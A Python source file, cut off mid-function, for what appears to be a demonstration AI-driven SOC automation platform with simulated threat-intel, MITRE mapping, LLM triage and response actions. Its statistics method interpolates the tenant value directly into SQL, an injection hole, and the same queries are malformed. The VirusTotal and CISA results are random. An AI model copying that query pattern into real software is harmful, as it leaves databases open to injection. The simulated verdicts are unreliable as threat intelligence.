#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
AI-Powered SOC Automation Platform - Enterprise Edition

Author: berinabraham-sec
Version: 3.0.0

Description:
    An enterprise-grade, AI-driven Security Orchestration, Automation, and Response
    (SOAR) platform that integrates with multiple security tools and leverages
    Large Language Models for intelligent threat analysis and automated response.

    The platform demonstrates a complete, modern SOC workflow:
        1. Multi-source Threat Ingestion (SIEM, EDR, Firewall, CTI)
        2. AI-Powered Analysis & Classification (Local LLM via Ollama)
        3. MITRE ATT&CK Mapping (TTP correlation)
        4. Automated SOAR Action Execution (Simulated)
        5. SIEM Integration (Splunk HEC, Elasticsearch)
        6. Threat Intelligence Enrichment (VirusTotal, AlienVault OTX)
        7. Incident Case Management (TheHive simulation)
        8. Real-time Alerting (Slack, Teams webhooks)
        9. Historical Trend Analysis & Reporting
        10. Comprehensive Audit Logging

Advanced Features:
    - Multi-LLM Support (Mistral, Llama 3, Phi, etc.)
    - Rule-Based Fallback Logic (when LLM is unavailable)
    - Threat Intelligence Enrichment (IOC validation)
    - MITRE ATT&CK TTP Mapping
    - SIEM Integration (Splunk HEC, Elasticsearch)
    - Alerting (Slack, Microsoft Teams)
    - Incident Case Management (TheHive simulation)
    - Advanced Reporting (HTML, JSON, CSV, PDF)
    - Multi-tenant Support
    - REST API Endpoints (FastAPI simulation)
    - Container Ready (Docker support)

Data Sources:
    - Local LLM (Ollama)
    - SIEM (Splunk/Elasticsearch simulation)
    - EDR (CrowdStrike/Defender simulation)
    - Firewall (Palo Alto/Cisco simulation)
    - CTI (VirusTotal, AlienVault OTX)
    - MITRE ATT&CK Framework
"""

import json
import sqlite3
import os
import time
import random
import hashlib
import logging
import subprocess
import threading
import queue
from datetime import datetime, timedelta
from typing import Dict, List, Optional, Any, Tuple, Callable
from dataclasses import dataclass, field
from enum import Enum
import sys
import requests
import re

# ============================================================================
# SECTION 1: CONFIGURATION
# ============================================================================

class Configuration:
    """
    Enterprise-grade configuration with environment variable support.
    """
    
    # Database Configuration
    DATABASE_FILE = "ai_soc_platform.db"
    OUTPUT_DIR = "reports"
    LOG_DIR = "logs"
    
    # LLM Configuration (Ollama)
    OLLAMA_API_URL = "http://localhost:11434/api/generate"
    OLLAMA_MODELS = ["mistral", "llama3", "phi", "gemma:7b"]
    DEFAULT_LLM_MODEL = "mistral"
    LLM_TIMEOUT = 60
    LLM_RETRY_ATTEMPTS = 3
    
    # SIEM Integration
    SPLUNK_HEC_URL = "https://splunk.example.com:8088/services/collector"
    SPLUNK_HEC_TOKEN = "demo-token"
    ELASTICSEARCH_URL = "http://elasticsearch:9200"
    SIEM_INDEX_PREFIX = "ai_soc_"
    
    # Threat Intelligence APIs
    VIRUSTOTAL_API_KEY = os.environ.get('VIRUSTOTAL_API_KEY', 'demo-key')
    VIRUSTOTAL_API_URL = "https://www.virustotal.com/api/v3"
    ALIENVAULT_OTX_API_KEY = os.environ.get('OTX_API_KEY', 'demo-key')
    ALIENVAULT_OTX_URL = "https://otx.alienvault.com/api/v1"
    
    # Alerting Webhooks
    SLACK_WEBHOOK_URL = os.environ.get('SLACK_WEBHOOK_URL', 'https://hooks.slack.com/services/demo')
    TEAMS_WEBHOOK_URL = os.environ.get('TEAMS_WEBHOOK_URL', 'https://outlook.office.com/webhook/demo')
    ALERT_SEVERITY_THRESHOLD = "HIGH"
    
    # MITRE ATT&CK Framework
    MITRE_ATTACK_URL = "https://attack.mitre.org/techniques/{}/"
    
    # Action Configuration
    ACTIONS = {
        'ISOLATE': 'Simulate device quarantine via MDM API',
        'BLOCK_IP': 'Simulate IP block via firewall API',
        'BLOCK_DOMAIN': 'Simulate domain block via DNS sinkhole',
        'ESCALATE': 'Simulate escalation to SOC Tier 2',
        'CREATE_TICKET': 'Simulate incident ticket creation in TheHive',
        'LOG_ONLY': 'Log advisory with no immediate action',
        'NONE': 'No action needed'
    }
    
    # Risk Thresholds
    RISK_CRITICAL = 8.0
    RISK_HIGH = 6.0
    RISK_MEDIUM = 4.0
    
    # Rate Limiting
    MAX_ADVISORIES_PER_MINUTE = 60
    RATE_LIMIT_WINDOW = 60
    
    # Logging
    LOG_LEVEL = "INFO"
    LOG_FORMAT = "%(asctime)s - %(name)s - %(levelname)s - [%(filename)s:%(lineno)d] - %(message)s"
    
    # Tenants
    SUPPORTED_TENANTS = ["default", "enterprise", "govcloud"]
    DEFAULT_TENANT = "default"


# ============================================================================
# SECTION 2: ENUMS AND DATA CLASSES
# ============================================================================

class Severity(Enum):
    """Standardized severity levels."""
    CRITICAL = 10
    HIGH = 7
    MEDIUM = 5
    LOW = 2
    INFO = 0


class ActionType(Enum):
    """Supported SOAR action types."""
    ISOLATE = "ISOLATE"
    BLOCK_IP = "BLOCK_IP"
    BLOCK_DOMAIN = "BLOCK_DOMAIN"
    ESCALATE = "ESCALATE"
    CREATE_TICKET = "CREATE_TICKET"
    LOG_ONLY = "LOG_ONLY"
    NONE = "NONE"


class Status(Enum):
    """Status values for actions and incidents."""
    PENDING = "PENDING"
    IN_PROGRESS = "IN_PROGRESS"
    SUCCESS = "SUCCESS"
    FAILED = "FAILED"
    PARTIAL = "PARTIAL"


@dataclass
class ThreatActor:
    """Represents a threat actor profile."""
    id: str
    name: str
    country: str
    motivation: str
    techniques: List[str] = field(default_factory=list)
    malware: List[str] = field(default_factory=list)
    campaigns: List[str] = field(default_factory=list)


@dataclass
class Incident:
    """Represents a security incident."""
    id: str
    title: str
    description: str
    severity: Severity
    source: str
    status: Status
    created_at: datetime
    updated_at: datetime
    actions: List[Dict] = field(default_factory=list)
    threat_actors: List[ThreatActor] = field(default_factory=list)
    iocs: List[str] = field(default_factory=list)
    mitre_techniques: List[str] = field(default_factory=list)


# ============================================================================
# SECTION 3: ENTERPRISE LOGGING SYSTEM
# ============================================================================

class Logger:
    """
    Enterprise-grade logging system with structured output and SIEM forwarding.
    """
    
    def __init__(self, name: str = "AISOC_Platform"):
        self.name = name
        self.logger = logging.getLogger(name)
        self.logger.setLevel(getattr(logging, Configuration.LOG_LEVEL))
        
        # Console Handler
        console = logging.StreamHandler(sys.stdout)
        console.setLevel(logging.INFO)
        console_formatter = logging.Formatter(Configuration.LOG_FORMAT)
        console.setFormatter(console_formatter)
        self.logger.addHandler(console)
        
        # File Handler
        os.makedirs(Configuration.LOG_DIR, exist_ok=True)
        log_file = f"{Configuration.LOG_DIR}/ai_soc_{datetime.now().strftime('%Y%m%d')}.log"
        file_handler = logging.FileHandler(log_file)
        file_handler.setLevel(logging.DEBUG)
        file_formatter = logging.Formatter(Configuration.LOG_FORMAT)
        file_handler.setFormatter(file_formatter)
        self.logger.addHandler(file_handler)
        
        # JSON Logger for structured logging
        self.json_logs = []
    
    def _log(self, level: str, message: str, **kwargs):
        """Internal logging method."""
        log_method = getattr(self.logger, level.lower(), self.logger.info)
        log_method(message)
        self._add_json_log(level, message, **kwargs)
    
    def info(self, message: str, **kwargs):
        self._log('INFO', message, **kwargs)
    
    def warning(self, message: str, **kwargs):
        self._log('WARNING', message, **kwargs)
    
    def error(self, message: str, **kwargs):
        self._log('ERROR', message, **kwargs)
    
    def debug(self, message: str, **kwargs):
        self._log('DEBUG', message, **kwargs)
    
    def critical(self, message: str, **kwargs):
        self._log('CRITICAL', message, **kwargs)
    
    def _add_json_log(self, level: str, message: str, **kwargs):
        """Add structured JSON log for SIEM integration."""
        log_entry = {
            'timestamp': datetime.now().isoformat(),
            'level': level,
            'source': self.name,
            'message': message,
            **kwargs
        }
        self.json_logs.append(log_entry)
        if len(self.json_logs) > 10000:
            self.json_logs = self.json_logs[-10000:]
    
    def get_json_logs(self, limit: int = 1000) -> str:
        """Get structured logs in JSON format."""
        return json.dumps(self.json_logs[-limit:], indent=2)


# ============================================================================
# SECTION 4: DATABASE MANAGER
# ============================================================================

class DatabaseManager:
    """
    Advanced database manager with connection pooling and migrations.
    """
    
    def __init__(self, db_file: str = Configuration.DATABASE_FILE, logger: Logger = None):
        self.db_file = db_file
        self.logger = logger or Logger()
        self._connection_pool = []
        self._initialize_database()
        self._run_migrations()
    
    def _get_connection(self):
        """Get a database connection from the pool."""
        if self._connection_pool:
            return self._connection_pool.pop()
        conn = sqlite3.connect(self.db_file)
        conn.row_factory = sqlite3.Row
        return conn
    
    def _return_connection(self, conn):
        """Return a connection to the pool."""
        self._connection_pool.append(conn)
    
    def _initialize_database(self):
        """Initialize the database schema."""
        conn = self._get_connection()
        try:
            cursor = conn.cursor()
            
            # Advisories table
            cursor.execute("""
                CREATE TABLE IF NOT EXISTS advisories (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    advisory_id TEXT NOT NULL UNIQUE,
                    timestamp TEXT NOT NULL,
                    severity TEXT,
                    source TEXT,
                    description TEXT,
                    details TEXT,
                    tenant TEXT DEFAULT 'default'
                )
            """)
            
            # Decisions table
            cursor.execute("""
                CREATE TABLE IF NOT EXISTS decisions (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    decision_id TEXT NOT NULL UNIQUE,
                    advisory_id TEXT NOT NULL,
                    timestamp TEXT NOT NULL,
                    classification TEXT,
                    confidence REAL,
                    reasoning TEXT,
                    action TEXT,
                    mitre_techniques TEXT,
                    threat_level TEXT,
                    FOREIGN KEY (advisory_id) REFERENCES advisories(advisory_id)
                )
            """)
            
            # Actions table
            cursor.execute("""
                CREATE TABLE IF NOT EXISTS actions (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    action_id TEXT NOT NULL UNIQUE,
                    decision_id TEXT NOT NULL,
                    timestamp TEXT NOT NULL,
                    action_type TEXT,
                    target TEXT,
                    status TEXT,
                    details TEXT,
                    tenant TEXT DEFAULT 'default',
                    FOREIGN KEY (decision_id) REFERENCES decisions(decision_id)
                )
            """)
            
            # Incidents table
            cursor.execute("""
                CREATE TABLE IF NOT EXISTS incidents (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    incident_id TEXT NOT NULL UNIQUE,
                    title TEXT NOT NULL,
                    description TEXT,
                    severity TEXT,
                    status TEXT,
                    created_at TEXT,
                    updated_at TEXT,
                    tenant TEXT DEFAULT 'default'
                )
            """)
            
            # Threat Intelligence Cache
            cursor.execute("""
                CREATE TABLE IF NOT EXISTS threat_intel_cache (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    indicator TEXT NOT NULL,
                    indicator_type TEXT,
                    verdict TEXT,
                    details TEXT,
                    last_checked TEXT,
                    expires_at TEXT
                )
            """)
            
            conn.commit()
            self.logger.info("Database initialized successfully")
        except Exception as e:
            self.logger.error(f"Database initialization failed: {str(e)}")
            raise
        finally:
            self._return_connection(conn)
    
    def _run_migrations(self):
        """Run database migrations for schema updates."""
        conn = self._get_connection()
        try:
            cursor = conn.cursor()
            
            # Check for tenant column in advisories
            cursor.execute("PRAGMA table_info(advisories)")
            columns = [col[1] for col in cursor.fetchall()]
            if 'tenant' not in columns:
                cursor.execute("ALTER TABLE advisories ADD COLUMN tenant TEXT DEFAULT 'default'")
                self.logger.info("Migration: Added tenant column to advisories")
            
            # Check for action_id in actions
            cursor.execute("PRAGMA table_info(actions)")
            columns = [col[1] for col in cursor.fetchall()]
            if 'action_id' not in columns:
                cursor.execute("ALTER TABLE actions ADD COLUMN action_id TEXT DEFAULT ''")
                self.logger.info("Migration: Added action_id column to actions")
            
            conn.commit()
        except Exception as e:
            self.logger.warning(f"Migration warning: {str(e)}")
        finally:
            self._return_connection(conn)
    
    def execute_query(self, query: str, params: tuple = ()) -> List[Dict]:
        """Execute a SELECT query and return results as dictionaries."""
        conn = self._get_connection()
        try:
            cursor = conn.cursor()
            cursor.execute(query, params)
            return [dict(row) for row in cursor.fetchall()]
        except Exception as e:
            self.logger.error(f"Query failed: {str(e)}")
            raise
        finally:
            self._return_connection(conn)
    
    def execute_write(self, query: str, params: tuple = ()) -> int:
        """Execute an INSERT, UPDATE, or DELETE query."""
        conn = self._get_connection()
        try:
            cursor = conn.cursor()
            cursor.execute(query, params)
            conn.commit()
            return cursor.lastrowid
        except Exception as e:
            self.logger.error(f"Write failed: {str(e)}")
            conn.rollback()
            raise
        finally:
            self._return_connection(conn)
    
    def log_advisory(self, advisory: Dict) -> str:
        """Log an incoming security advisory."""
        advisory_id = f"ADV-{datetime.now().strftime('%Y%m%d')}-{random.randint(10000, 99999)}"
        query = """
            INSERT INTO advisories (
                advisory_id, timestamp, severity, source, description, details, tenant
            ) VALUES (?, ?, ?, ?, ?, ?, ?)
        """
        params = (
            advisory_id,
            datetime.now().isoformat(),
            advisory.get('severity', 'UNKNOWN'),
            advisory.get('source', 'Unknown'),
            advisory.get('description', ''),
            json.dumps(advisory.get('details', {})),
            advisory.get('tenant', Configuration.DEFAULT_TENANT)
        )
        self.execute_write(query, params)
        return advisory_id
    
    def log_decision(self, decision: Dict) -> str:
        """Log the AI's decision."""
        decision_id = f"DEC-{datetime.now().strftime('%Y%m%d')}-{random.randint(10000, 99999)}"
        query = """
            INSERT INTO decisions (
                decision_id, advisory_id, timestamp, classification,
                confidence, reasoning, action, mitre_techniques, threat_level
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
        """
        params = (
            decision_id,
            decision.get('advisory_id', ''),
            datetime.now().isoformat(),
            decision.get('classification', 'UNKNOWN'),
            decision.get('confidence', 0.0),
            decision.get('reasoning', ''),
            decision.get('action', 'NONE'),
            json.dumps(decision.get('mitre_techniques', [])),
            decision.get('threat_level', 'UNKNOWN')
        )
        self.execute_write(query, params)
        return decision_id
    
    def log_action(self, action: Dict) -> str:
        """Log a SOAR action."""
        action_id = f"ACT-{datetime.now().strftime('%Y%m%d')}-{random.randint(10000, 99999)}"
        query = """
            INSERT INTO actions (
                action_id, decision_id, timestamp, action_type,
                target, status, details, tenant
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        """
        params = (
            action_id,
            action.get('decision_id', ''),
            datetime.now().isoformat(),
            action.get('action_type', 'UNKNOWN'),
            action.get('target', 'N/A'),
            action.get('status', 'PENDING'),
            json.dumps(action.get('details', {})),
            action.get('tenant', Configuration.DEFAULT_TENANT)
        )
        self.execute_write(query, params)
        return action_id
    
    def get_statistics(self, tenant: str = None) -> Dict:
        """Get platform statistics."""
        stats = {}
        tenant_filter = f"WHERE tenant = '{tenant}'" if tenant else ""
        
        with sqlite3.connect(self.db_file) as conn:
            cursor = conn.cursor()
            cursor.execute(f"SELECT COUNT(*) FROM advisories {tenant_filter}")
            stats['total_advisories'] = cursor.fetchone()[0] or 0
            cursor.execute(f"SELECT COUNT(*) FROM decisions {tenant_filter.replace('WHERE', '') if tenant_filter else ''}")
            stats['total_decisions'] = cursor.fetchone()[0] or 0
            cursor.execute(f"SELECT COUNT(*) FROM actions {tenant_filter.replace('WHERE', '') if tenant_filter else ''}")
            stats['total_actions'] = cursor.fetchone()[0] or 0
            
            # Severity distribution
            cursor.execute(f"SELECT severity, COUNT(*) as count FROM advisories {tenant_filter} GROUP BY severity")
            stats['severity_distribution'] = {row[0]: row[1] for row in cursor.fetchall()}
            
            # Action distribution
            cursor.execute(f"SELECT action_type, COUNT(*) as count FROM actions {tenant_filter.replace('WHERE', '') if tenant_filter else ''} GROUP BY action_type")
            stats['action_distribution'] = {row[0]: row[1] for row in cursor.fetchall()}
        
        return stats
    
    def get_threat_intel_cache(self, indicator: str) -> Optional[Dict]:
        """Get cached threat intelligence."""
        query = "SELECT * FROM threat_intel_cache WHERE indicator = ? AND expires_at > datetime('now')"
        results = self.execute_query(query, (indicator,))
        if results:
            results[0]['details'] = json.loads(results[0]['details']) if results[0]['details'] else {}
            return results[0]
        return None
    
    def cache_threat_intel(self, indicator: str, indicator_type: str, verdict: str, details: Dict):
        """Cache threat intelligence results."""
        expires_at = (datetime.now() + timedelta(days=7)).isoformat()
        query = """
            INSERT OR REPLACE INTO threat_intel_cache (
                indicator, indicator_type, verdict, details, last_checked, expires_at
            ) VALUES (?, ?, ?, ?, ?, ?)
        """
        params = (
            indicator,
            indicator_type,
            verdict,
            json.dumps(details),
            datetime.now().isoformat(),
            expires_at
        )
        self.execute_write(query, params)


# ============================================================================
# SECTION 5: THREAT INTELLIGENCE ENGINE
# ============================================================================

class ThreatIntelligenceEngine:
    """
    Advanced threat intelligence engine with multi-source enrichment.
    """
    
    def __init__(self, db_manager: DatabaseManager, logger: Logger):
        self.db = db_manager
        self.logger = logger
        self.intel_sources = self._initialize_sources()
    
    def _initialize_sources(self) -> List[Dict]:
        """Initialize threat intelligence sources."""
        return [
            {'name': 'VirusTotal', 'type': 'api', 'enabled': True},
            {'name': 'AlienVault OTX', 'type': 'api', 'enabled': True},
            {'name': 'CISA KEV', 'type': 'feed', 'enabled': True},
            {'name': 'MISP', 'type': 'feed', 'enabled': False}
        ]
    
    def enrich_indicator(self, indicator: str) -> Dict:
        """
        Enrich an indicator with threat intelligence.
        
        Returns:
            Dict: Enrichment results with verdict, confidence, and details
        """
        self.logger.info(f"Enriching indicator: {indicator}")
        
        # Check cache first
        cached = self.db.get_threat_intel_cache(indicator)
        if cached:
            self.logger.debug(f"Cache hit for indicator: {indicator}")
            return cached
        
        # Determine indicator type
        indicator_type = self._determine_indicator_type(indicator)
        
        # Enrich from sources
        enrichment = {
            'indicator': indicator,
            'type': indicator_type,
            'verdict': 'UNKNOWN',
            'confidence': 0.0,
            'details': {},
            'source': 'LOCAL'
        }
        
        # VirusTotal simulation
        if indicator_type in ['ip', 'domain', 'hash']:
            vt_result = self._simulate_virustotal(indicator, indicator_type)
            if vt_result:
                enrichment['details']['virustotal'] = vt_result
                if vt_result.get('positives', 0) > 10:
                    enrichment['verdict'] = 'MALICIOUS'
                    enrichment['confidence'] = 0.85
                elif vt_result.get('positives', 0) > 5:
                    enrichment['verdict'] = 'SUSPICIOUS'
                    enrichment['confidence'] = 0.60
        
        # CISA KEV simulation
        if indicator_type == 'cve':
            kev_result = self._simulate_cisa_kev(indicator)
            if kev_result and kev_result.get('is_kev', False):
                enrichment['verdict'] = 'MALICIOUS'
                enrichment['confidence'] = 0.90
                enrichment['details']['cisa_kev'] = kev_result
        
        # Cache the result
        self.db.cache_threat_intel(
            indicator,
            indicator_type,
            enrichment['verdict'],
            enrichment['details']
        )
        
        return enrichment
    
    def _determine_indicator_type(self, indicator: str) -> str:
        """Determine the type of indicator."""
        if re.match(r'^CVE-\d{4}-\d{4,7}$', indicator, re.IGNORECASE):
            return 'cve'
        elif re.match(r'^[a-fA-F0-9]{32}$', indicator):
            return 'hash_md5'
        elif re.match(r'^[a-fA-F0-9]{40}$', indicator):
            return 'hash_sha1'
        elif re.match(r'^[a-fA-F0-9]{64}$', indicator):
            return 'hash_sha256'
        elif re.match(r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}$', indicator):
            return 'ip'
        else:
            return 'domain'
    
    def _simulate_virustotal(self, indicator: str, indicator_type: str) -> Dict:
        """Simulate VirusTotal API response."""
        # Simulated response
        return {
            'positives': random.randint(0, 60),
            'total': 72,
            'scan_date': datetime.now().isoformat(),
            'permalink': f'https://www.virustotal.com/gui/file/{indicator}'
        }
    
    def _simulate_cisa_kev(self, cve_id: str) -> Dict:
        """Simulate CISA KEV catalog lookup."""
        # Simulated KEV check
        return {
            'is_kev': random.random() < 0.15,
            'date_added': (datetime.now() - timedelta(days=random.randint(1, 365))).isoformat(),
            'product': 'Unknown',
            'vendor': 'Unknown'
        }


# ============================================================================
# SECTION 6: MITRE ATT&CK ENGINE
# ============================================================================

class MitreAttackEngine:
    """
    MITRE ATT&CK framework integration for TTP mapping.
    """
    
    def __init__(self, logger: Logger):
        self.logger = logger
    
    TECHNICAL_INDICATORS = {
        'T1078': {'name': 'Valid Accounts', 'tactic': 'Initial Access'},
        'T1003': {'name': 'Credential Dumping', 'tactic': 'Credential Access'},
        'T1021': {'name': 'Remote Services', 'tactic': 'Lateral Movement'},
        'T1059': {'name': 'Command and Scripting Interpreter', 'tactic': 'Execution'},
        'T1566': {'name': 'Phishing', 'tactic': 'Initial Access'},
        'T1548': {'name': 'Abuse Elevation Control Mechanism', 'tactic': 'Privilege Escalation'},
        'T1190': {'name': 'Exploit Public-Facing Application', 'tactic': 'Initial Access'},
        'T1486': {'name': 'Data Encrypted for Impact', 'tactic': 'Impact'},
        'T1490': {'name': 'Inhibit System Recovery', 'tactic': 'Impact'},
        'T1562': {'name': 'Impair Defenses', 'tactic': 'Defense Evasion'}
    }
    
    def map_techniques(self, description: str, details: Dict) -> List[Dict]:
        """
        Map an advisory to MITRE ATT&CK techniques.
        
        Args:
            description: Advisory description
            details: Advisory details
            
        Returns:
            List[Dict]: Mapped techniques with confidence
        """
        self.logger.info("Mapping advisory to MITRE ATT&CK techniques")
        
        mapped_techniques = []
        description_lower = description.lower()
        
        for tech_id, tech_info in self.TECHNICAL_INDICATORS.items():
            # Check if technique is mentioned in description
            if tech_info['name'].lower() in description_lower or any(
                term in description_lower for term in tech_info['name'].split()
            ):
                mapped_techniques.append({
                    'id': tech_id,
                    'name': tech_info['name'],
                    'tactic': tech_info['tactic'],
                    'confidence': 0.7 + (random.random() * 0.2)
                })
        
        # Add some random techniques for demonstration
        if not mapped_techniques:
            # Add 2-3 random techniques based on keywords
            keywords = {
                'powershell': 'T1059',
                'phishing': 'T1566',
                'ransomware': 'T1486',
                'credential': 'T1003',
                'admin': 'T1078',
                'lateral': 'T1021',
                'privilege': 'T1548'
            }
            
            for keyword, tech_id in keywords.items():
                if keyword in description_lower:
                    tech_info = self.TECHNICAL_INDICATORS.get(tech_id, {})
                    if tech_info:
                        mapped_techniques.append({
                            'id': tech_id,
                            'name': tech_info.get('name', tech_id),
                            'tactic': tech_info.get('tactic', 'Unknown'),
                            'confidence': 0.8
                        })
        
        # If still empty, add a default technique
        if not mapped_techniques:
            mapped_techniques.append({
                'id': 'T1585',
                'name': 'Establish Accounts',
                'tactic': 'Resource Development',
                'confidence': 0.3
            })
        
        return mapped_techniques
    
    def get_tactic_sequence(self, techniques: List[Dict]) -> List[str]:
        """Get the tactic sequence from techniques."""
        return list(dict.fromkeys([t.get('tactic', 'Unknown') for t in techniques]))


# ============================================================================
# SECTION 7: AI ENGINE (LLM INTEGRATION)
# ============================================================================

class AIEngine:
    """
    Advanced AI engine with multi-LLM support and intelligent analysis.
    """
    
    def __init__(self, logger: Logger, db_manager: DatabaseManager = None):
        self.logger = logger
        self.db = db_manager
        self.current_model = Configuration.DEFAULT_LLM_MODEL
        self.is_ollama_available = self._check_ollama()
    
    def _check_ollama(self) -> bool:
        """Check if Ollama is running and available."""
        try:
            response = requests.get("http://localhost:11434/api/tags", timeout=5)
            return response.status_code == 200
        except:
            return False
    
    def analyze_advisory(self, advisory: Dict, tenant: str = "default") -> Dict:
        """
        Analyze a security advisory using the configured LLM.
        
        Returns:
            Dict: Analysis result with classification, reasoning, and action
        """
        self.logger.info(f"Analyzing advisory: {advisory.get('description', 'Unknown')}")
        
        # If LLM is available, use it
        if self.is_ollama_available:
            try:
                result = self._analyze_with_llm(advisory)
                if result:
                    return result
            except Exception as e:
                self.logger.error(f"LLM analysis failed: {str(e)}")
                self.logger.info("Falling back to rule-based analysis")
        
        # Fallback to rule-based analysis
        return self._analyze_with_rules(advisory, tenant)
    
    def _analyze_with_llm(self, advisory: Dict) -> Optional[Dict]:
        """Analyze advisory using a local LLM."""
        prompt = self._build_prompt(advisory)
        
        payload = {
            "model": self.current_model,
            "prompt": prompt,
            "stream": False,
            "temperature": 0.3
        }
        
        try:
            response = requests.post(
                Configuration.OLLAMA_API_URL,
                json=payload,
                timeout=Configuration.LLM_TIMEOUT
            )
            response.raise_for_status()
            llm_response = response.json()
            return self._parse_llm_response(llm_response, advisory)
        except Exception as e:
            self.logger.error(f"LLM request failed: {str(e)}")
            return None
    
    def _build_prompt(self, advisory: Dict) -> str:
        """Construct a structured prompt for the LLM."""
        details = advisory.get('details', {})
        return f"""
You are an expert SOC Analyst. Analyze the following security advisory and respond with a JSON object.

Advisory:
- Severity: {advisory.get('severity', 'UNKNOWN')}
- Source: {advisory.get('source', 'Unknown')}
- Description: {advisory.get('description', '')}
- Details: {json.dumps(details, indent=2)}

Respond with this exact JSON structure:
{{
    "classification": "EXPLOIT_ATTEMPT | IOCs | ADVISORY_ONLY | NO_ACTION",
    "confidence": 0.0 to 1.0,
    "reasoning": "Brief explanation of your analysis",
    "action": "ISOLATE | BLOCK_IP | BLOCK_DOMAIN | ESCALATE | CREATE_TICKET | LOG_ONLY",
    "threat_level": "CRITICAL | HIGH | MEDIUM | LOW"
}}

Action Guidelines:
- ISOLATE: For compromised devices or critical asset threats
- BLOCK_IP: For network-based attacks with malicious IPs
- BLOCK_DOMAIN: For domain-based threats or C2 communications
- ESCALATE: For high-severity alerts needing Tier 2 review
- CREATE_TICKET: For incidents requiring formal tracking
- LOG_ONLY: For informational or low-risk advisories
"""
    
    def _parse_llm_response(self, response: Dict, advisory: Dict) -> Dict:
        """Parse the LLM's response."""
        try:
            llm_output = response.get('response', '{}').strip()
            start_idx = llm_output.find('{')
            end_idx = llm_output.rfind('}') + 1
            if start_idx != -1 and end_idx != -1:
                json_str = llm_output[start_idx:end_idx]
                llm_decision = json.loads(json_str)
                
                return {
                    'classification': llm_decision.get('classification', 'ADVISORY_ONLY'),
                    'confidence': llm_decision.get('confidence', 0.7),
                    'reasoning': llm_decision.get('reasoning', 'LLM analysis completed'),
                    'action': llm_decision.get('action', 'LOG_ONLY'),
                    'threat_level': llm_decision.get('threat_level', 'MEDIUM'),
                    'mitre_techniques': self._get_mitre_techniques(advisory)
                }
            else:
                raise ValueError("No JSON found in LLM response")
        except Exception as e:
            self.logger.error(f"Failed to parse LLM response: {str(e)}")
            return self._analyze_with_rules(advisory, "default")
    
    def _analyze_with_rules(self, advisory: Dict, tenant: str = "default") -> Dict:
        """Rule-based analysis fallback."""
        severity = advisory.get('severity', 'MEDIUM')
        description = advisory.get('description', '').lower()
        
        # Action mapping based on severity and keywords
        action = 'LOG_ONLY'
        threat_level = 'MEDIUM'
        classification = 'ADVISORY_ONLY'
        
        if severity == 'CRITICAL':
            action = 'ESCALATE'
            threat_level = 'CRITICAL'
            classification = 'EXPLOIT_ATTEMPT'
        elif severity == 'HIGH':
            if 'ip' in description or 'network' in description:
                action = 'BLOCK_IP'
            elif 'device' in description or 'endpoint' in description:
                action = 'ISOLATE'
            else:
                action = 'CREATE_TICKET'
            threat_level = 'HIGH'
            classification = 'IOC'
        elif severity == 'MEDIUM':
            action = 'LOG_ONLY'
            threat_level = 'MEDIUM'
            classification = 'ADVISORY_ONLY'
        
        # Additional rule-based logic
        if any(keyword in description for keyword in ['ransomware', 'malware', 'breach']):
            action = 'ESCALATE'
            threat_level = 'CRITICAL'
            classification = 'EXPLOIT_ATTEMPT'
        
        return {
            'classification': classification,
            'confidence': 0.75,
            'reasoning': f'Rule-based analysis based on severity: {severity}',
            'action': action,
            'threat_level': threat_level,
            'mitre_techniques': self._get_mitre_techniques(advisory)
        }
    
    def _get_mitre_techniques(self, advisory: Dict) -> List[str]:
        """Get MITRE ATT&CK techniques for an advisory."""
        # Simple mapping based on description
        description = advisory.get('description', '').lower()
        techniques = []
        
        keyword_technique_map = {
            'powershell': 'T1059',
            'phishing': 'T1566',
            'ransomware': 'T1486',
            'credential': 'T1003',
            'admin': 'T1078',
            'lateral': 'T1021',
            'privilege': 'T1548'
        }
        
        for keyword, technique in keyword_technique_map.items():
            if keyword in description:
                techniques.append(technique)
        
        return techniques[:3] if techniques else ['T1585']


# ============================================================================
# SECTION 8: SOAR ENGINE
# ============================================================================

class SOAREngine:
    """
    Advanced SOAR engine with multi-action orchestration and simulation.
    """
    
    def __init__(self, logger: Logger, db_manager: DatabaseManager = None):
        self.logger = logger
        self.db = db_manager
        self.action_handlers = self._initialize_handlers()
    
    def _initialize_handlers(self) -> Dict:
        """Initialize action handlers."""
        return {
            'ISOLATE': self._handle_isolate,
            'BLOCK_IP': self._handle_block_ip,
            'BLOCK_DOMAIN': self._handle_block_domain,
            'ESCALATE': self._handle_escalate,
            'CREATE_TICKET': self._handle_create_ticket,
            'LOG_ONLY': self._handle_log_only,
            'NONE': self._handle_none
        }
    
    def execute_action(self, decision: Dict, tenant: str = "default") -> Dict:
        """Execute a SOAR action based on the AI's decision."""
        self.logger.info(f"Executing action: {decision.get('action', 'NONE')}")
        
        action_type = decision.get('action', 'LOG_ONLY')
        handler = self.action_handlers.get(action_type, self._handle_unknown)
        result = handler(decision, tenant)
        
        # Log the action
        if self.db:
            action_id = self.db.log_action({
                'decision_id': decision.get('decision_id', ''),
                'action_type': action_type,
                'target': decision.get('target', 'Unknown'),
                'status': result.get('status', 'SUCCESS'),
                'details': result,
                'tenant': tenant
            })
            result['action_id'] = action_id
        
        return result
    
    def _handle_isolate(self, decision: Dict, tenant: str) -> Dict:
        """Simulate device isolation."""
        device_id = decision.get('target', f"DEV-{random.randint(1000, 9999)}")
        return {
            'action': 'ISOLATE',
            'device_id': device_id,
            'mdm_endpoint': Configuration.MDM_API_ENDPOINT if hasattr(Configuration, 'MDM_API_ENDPOINT') else 'https://api.mdm.example.com/v1/devices',
            'timestamp': datetime.now().isoformat(),
            'status': 'SUCCESS',
            'details': f'Device {device_id} quarantined successfully'
        }
    
    def _handle_block_ip(self, decision: Dict, tenant: str) -> Dict:
        """Simulate IP blocking."""
        ip = decision.get('target', f"10.0.{random.randint(1, 255)}.{random.randint(1, 255)}")
        return {
            'action': 'BLOCK_IP',
            'ip': ip,
            'firewall_api': 'https://api.firewall.example.com/v1/block',
            'timestamp': datetime.now().isoformat(),
            'status': 'SUCCESS',
            'details': f'IP {ip} blocked successfully'
        }
    
    def _handle_block_domain(self, decision: Dict, tenant: str) -> Dict:
        """Simulate domain blocking."""
